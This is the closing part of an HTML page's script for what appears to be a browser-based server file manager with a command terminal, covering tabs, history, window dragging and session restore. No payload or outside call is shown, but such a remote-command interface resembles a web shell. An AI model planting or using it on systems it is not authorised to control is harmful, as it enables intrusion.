  if(e.key==='Enter'){ var c=v.trim(); if(c){ trun(c); this.value=''; paintGhost(); } return; }
  if(e.key==='ArrowUp'){ e.preventDefault();
    if(sess&&sess.histIdx>0){ sess.histIdx--; this.value=sess.hist[sess.histIdx]||''; paintGhost(); } return; }
  if(e.key==='ArrowDown'){ e.preventDefault();
    if(sess){ if(sess.histIdx<sess.hist.length-1){ sess.histIdx++; this.value=sess.hist[sess.histIdx]||''; }
      else { sess.histIdx=sess.hist.length; this.value=''; } }
    paintGhost(); return; }
  if(e.key==='l'&&e.ctrlKey){ e.preventDefault(); $('tout').innerHTML=''; if(sess) sess.output=''; return; }
  if(e.key==='t'&&e.ctrlKey){ e.preventDefault(); termNewTab(); return; }
  if(e.key==='w'&&e.ctrlKey){ e.preventDefault(); termCloseTab(TACT); return; }
});
/* drag terminal window — no CSS transition while dragging for instant follow */
(function(){
  var bar=$('twbar'), w=$('termwin'), dx=0, dy=0, dragging=false;
  if(!bar||!w) return;
  bar.addEventListener('mousedown',function(e){
    if(e.target.closest('.ttab')||e.target.closest('.wb')) return;
    if(TMAX||TMIN) return;
    dragging=true; bar.classList.add('drag');
    w.classList.remove('anim'); /* ensure no lag from transitions */
    var r=w.getBoundingClientRect(); dx=e.clientX-r.left; dy=e.clientY-r.top;
    w.style.transform='none';
    w.style.width=r.width+'px'; w.style.height=r.height+'px';
    w.style.left=r.left+'px'; w.style.top=r.top+'px';
    w.style.right='auto'; w.style.bottom='auto';
    function mv(ev){ if(!dragging) return;
      w.style.left=(ev.clientX-dx)+'px'; w.style.top=(ev.clientY-dy)+'px'; }
    function up(){ dragging=false; bar.classList.remove('drag');
      termSaveRect(w); /* remember this position for minimize restore */
      document.removeEventListener('mousemove',mv); document.removeEventListener('mouseup',up); }
    document.addEventListener('mousemove',mv); document.addEventListener('mouseup',up);
    e.preventDefault();
  });
  bar.addEventListener('dblclick',function(e){ if(e.target.closest('.ttab')||e.target.closest('.wb')) return; termMax(); });
})();

function tickClock(){
  var el=$('sclock'); if(!el) return;
  var d=new Date();
  function z(n){ return n<10?'0'+n:''+n; }
  el.textContent=z(d.getHours())+':'+z(d.getMinutes())+':'+z(d.getSeconds());
}
setInterval(tickClock,1000); tickClock();

function boot(){
  try{
    updHead(BH_INIT);
    renderSysInfo(BH_INIT.info);
    syncSortBar();
    renderDirTabs();
    var q=parseHash();
    stLoad().then(function(st){
      if(st&&st.theme) applyTheme(st.theme==='light');
      CWD=(st&&st.cwd)||q.path||BH_INIT.cwd||'/';
      setPath(CWD);
      if(st&&st.filter){ FILTER=st.filter; var fi=$('filter'); if(fi) fi.value=FILTER; }
      var fr=$('ffree'); if(fr) fr.textContent=sz(BH_INIT.free)+' free';
      bootScreen(450,function(){
        fm.go(CWD,null,true).then(function(){
          if(!location.hash) pushHash({action:'fileman',path:CWD});
          LAST=location.hash;
          if(st&&st.tabs&&st.tabs.length) st.tabs.forEach(function(f){ openAbs(f); });
          else if(q.file) openFile(q.file);
          /* restore terminal sessions quietly; reopen only if it was open last time */
          if(st&&st.termTabs&&st.termTabs.length){
            st.termTabs.forEach(function(tt,idx){
              if(!TSESS[idx]) termNewTab(tt.cwd||CWD);
              else { TSESS[idx].cwd=tt.cwd||TSESS[idx].cwd; if(tt.title) TSESS[idx].title=tt.title; }
            });
            if(typeof st.termAct==='number' && st.termAct>=0) TACT=Math.min(st.termAct,TSESS.length-1);
            termRenderTabs();
            if(st.termOpen){ termToggle(); }
          }
          termSyncIcon();
        }).catch(fail);
      });
    });
  }catch(e){ toast('boot: '+e.message,true); hideLoader(); }
}
window.addEventListener('popstate',function(){
  LAST=location.hash;
  var q=parseHash();
  if(q.href) return;
  if(q.action==='fileman') fm.go(q.path||CWD,null,true).then(function(){ if(q.file) openFile(q.file); }).catch(fail);
});
boot();
</script>
</body></html>